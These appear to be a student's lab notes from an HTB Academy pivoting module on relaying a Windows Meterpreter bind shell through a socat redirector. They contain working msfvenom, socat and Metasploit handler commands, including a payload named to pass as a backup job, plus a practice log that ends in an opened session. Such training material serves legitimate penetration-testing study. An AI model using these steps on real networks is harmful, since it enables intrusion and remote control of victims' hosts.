Socat Redirection with a Bind Shell

HTB Academy CPTS path, module notes for Ebenezer (Pivoting, Tunneling, and Port Forwarding)

Bind Shell vs Reverse Shell Redirection
Reverse shell (previous note): the Windows target connects out to socat on the pivot, which relays to the attack host's listener.
Bind shell (this note): the Windows target itself starts a listener and binds to a port. The attack host then has to reach in to that port — via a socat redirector on the pivot and a Metasploit bind handler.
The Setup
Windows target: runs a bind shell payload, listens on a chosen port.
Ubuntu pivot: runs socat, listening for the attack host's connection and forwarding it to the Windows target's bind port.
Attack host: runs a Metasploit bind handler, configured to connect to socat on the pivot.
1. Create the Windows Bind Shell Payload
msfvenom -p windows/x64/meterpreter/bind_tcp -f exe -o backupjob.exe LPORT=8443
No LHOST needed — the payload binds and listens locally on the Windows host, port 8443.
Transfer and execute this on the Windows target (using the same transfer techniques as earlier sections).
2. Start the Socat Bind Shell Listener on the Pivot
socat TCP4-LISTEN:8080,fork TCP4:172.16.5.19:8443
Listens on the Ubuntu server's port 8080.
Forwards incoming connections to the Windows target (172.16.5.19) on port 8443, where the bind payload is listening.
3. Configure the Metasploit Bind Handler
use exploit/multi/handler
set payload windows/x64/meterpreter/bind_tcp
set RHOST 10.129.202.64
set LPORT 8080
run
RHOST is set to the Ubuntu pivot's IP (not the Windows target) — the handler connects out to socat.
LPORT matches socat's listening port (8080).
4. Result

Executing the payload on the Windows target causes the bind handler to connect through socat on the pivot, completing a Meterpreter session, e.g. 10.10.14.18:46253 -> 10.129.202.64:8080. getuid confirms the session (INLANEFREIGHT\victor).

Traffic Flow Summary
Metasploit bind handler (attack host)
        │  connects to pivot:8080
        ▼
socat TCP4-LISTEN:8080 (Ubuntu pivot)
        │  forwards to
        ▼
Windows target:8443 (bind_tcp payload, listening)
Quick Command Reference
Command	Purpose
msfvenom -p windows/x64/meterpreter/bind_tcp -f exe -o <file> LPORT=<port>	Build a bind shell payload (no LHOST)
socat TCP4-LISTEN:<pivot_port>,fork TCP4:<target_ip>:<target_port>	Redirect pivot's incoming connections to the target's bind port
use exploit/multi/handler + set payload .../bind_tcp + set RHOST <pivot_ip> + set LPORT <pivot_port> + run	Bind handler connects out through the pivot
Key Takeaways
Bind shells flip the connection direction compared to reverse shells: the target listens, and the attacker connects in.
The socat redirector still sits on the pivot either way, but here it relays the attack host's outbound connection to the target's bind port, rather than relaying the target's outbound connection to the attack host.
For a bind handler, RHOST is the pivot's IP (where you're connecting to), not the target's — because you're connecting to socat, which then reaches the target.
No LHOST is set on the payload itself, since it isn't calling back anywhere; it's just opening a listening port locally.
This technique is handy when outbound connections from the target network are more restricted than inbound ones, or as an alternative when reverse shells aren't viable.
My Notes / To Work On

QUESTION 1
What Meterpreter payload did we use to catch the bind shell session? (Submit the full path as the answer)
answer : windows/x64/meterpreter/bind_tcp

PRACTICE
> msfvenom -p windows/x64/meterpreter/bind_tcp -f exe -o backupjob.exe LPORT=8443
> ssh ubuntu@10.129.245.38
ubuntu@WEB01:~$ socat TCP4-LISTEN:8080,fork TCP4:172.16.5.19:8443

> sudo msfconsole
msf > use exploit/multi/handler
[*] Using configured payload windows/x64/meterpreter/reverse_https
msf exploit(multi/handler) > set payload windows/x64/meterpreter/bind_tcp
payload => windows/x64/meterpreter/bind_tcp
msf exploit(multi/handler) > set RHOST 10.129.245.38
RHOST => 10.129.245.38
msf exploit(multi/handler) > set LPORT 8080
LPORT => 8080
msf exploit(multi/handler) > run
[*] Started bind TCP handler against 10.129.245.38:8080
[*] Sending stage (255671 bytes) to 10.129.245.38
[-] Meterpreter session 2 is not valid and will be closed
[*] 10.129.245.38 - Meterpreter session 2 closed.

then i transfer the payload to then windows and execute it

msf exploit(multi/handler) > run
[*] Started bind TCP handler against 10.129.245.38:8080
[*] Sending stage (255671 bytes) to 10.129.245.38
[*] Meterpreter session 3 opened (10.10.17.56:45977 -> 10.129.245.38:8080) at 2026-10-21 20:47:18 +0100

meterpreter > 

